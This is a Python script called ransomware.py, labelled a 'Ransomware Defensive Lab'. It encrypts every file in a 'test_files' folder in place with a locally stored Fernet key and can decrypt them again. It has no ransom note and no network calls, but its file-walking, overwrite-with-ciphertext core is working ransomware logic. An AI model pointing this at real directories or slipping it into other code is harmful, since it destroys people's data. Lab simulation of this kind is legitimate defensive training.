import os
from cryptography.fernet import Fernet, InvalidToken


TARGET_DIRECTORY = "test_files"
KEY_FILE = "key.key"
SCRIPT_FILE = "ransomware.py"


def generate_key():
    key = Fernet.generate_key()

    with open(KEY_FILE, "wb") as key_file:
        key_file.write(key)

    return key


def load_key():
    if not os.path.exists(KEY_FILE):
        raise FileNotFoundError(f"Key file not found: {KEY_FILE}")

    with open(KEY_FILE, "rb") as key_file:
        return key_file.read()


def locate_files(directory):
    located_files = []

    for root, _, files in os.walk(directory):
        for name in files:
            if name == SCRIPT_FILE or name == KEY_FILE:
                continue

            located_files.append(os.path.join(root, name))

    return located_files


def encrypt_file(file_path, fernet):
    with open(file_path, "rb") as file:
        original_data = file.read()

    encrypted_data = fernet.encrypt(original_data)

    with open(file_path, "wb") as file:
        file.write(encrypted_data)


def decrypt_file(file_path, fernet):
    with open(file_path, "rb") as file:
        encrypted_data = file.read()

    decrypted_data = fernet.decrypt(encrypted_data)

    with open(file_path, "wb") as file:
        file.write(decrypted_data)


def encrypt_test_files():
    if not os.path.isdir(TARGET_DIRECTORY):
        print(f"Test directory not found: {TARGET_DIRECTORY}")
        return

    if os.path.exists(KEY_FILE):
        key = load_key()
        print("Using the existing encryption key.")
    else:
        key = generate_key()
        print("Generated a new encryption key.")

    fernet = Fernet(key)
    files = locate_files(TARGET_DIRECTORY)
    encrypted_count = 0

    for file_path in files:
        try:
            encrypt_file(file_path, fernet)
            print(f"Encrypted: {file_path}")
            encrypted_count += 1
        except Exception as error:
            print(f"Failed to encrypt {file_path}: {error}")

    print(f"\nEncryption complete. Encrypted {encrypted_count} file(s).")
    print(f"The key is stored in: {KEY_FILE}")


def decrypt_test_files():
    if not os.path.isdir(TARGET_DIRECTORY):
        print(f"Test directory not found: {TARGET_DIRECTORY}")
        return

    try:
        key = load_key()
    except FileNotFoundError as error:
        print(error)
        return

    fernet = Fernet(key)
    files = locate_files(TARGET_DIRECTORY)
    decrypted_count = 0

    for file_path in files:
        try:
            decrypt_file(file_path, fernet)
            print(f"Decrypted: {file_path}")
            decrypted_count += 1
        except InvalidToken:
            print(f"Skipped: {file_path} is not encrypted with this key")
        except Exception as error:
            print(f"Failed to decrypt {file_path}: {error}")

    print(f"\nDecryption complete. Decrypted {decrypted_count} file(s).")


def main():
    print("Ransomware Defensive Lab")
    print("1. Encrypt test files")
    print("2. Decrypt test files")
    print("3. Exit")

    choice = input("Choose an option: ").strip()

    if choice == "1":
        encrypt_test_files()
    elif choice == "2":
        decrypt_test_files()
    elif choice == "3":
        print("Exiting.")
    else:
        print("Invalid option.")


if __name__ == "__main__":
    main()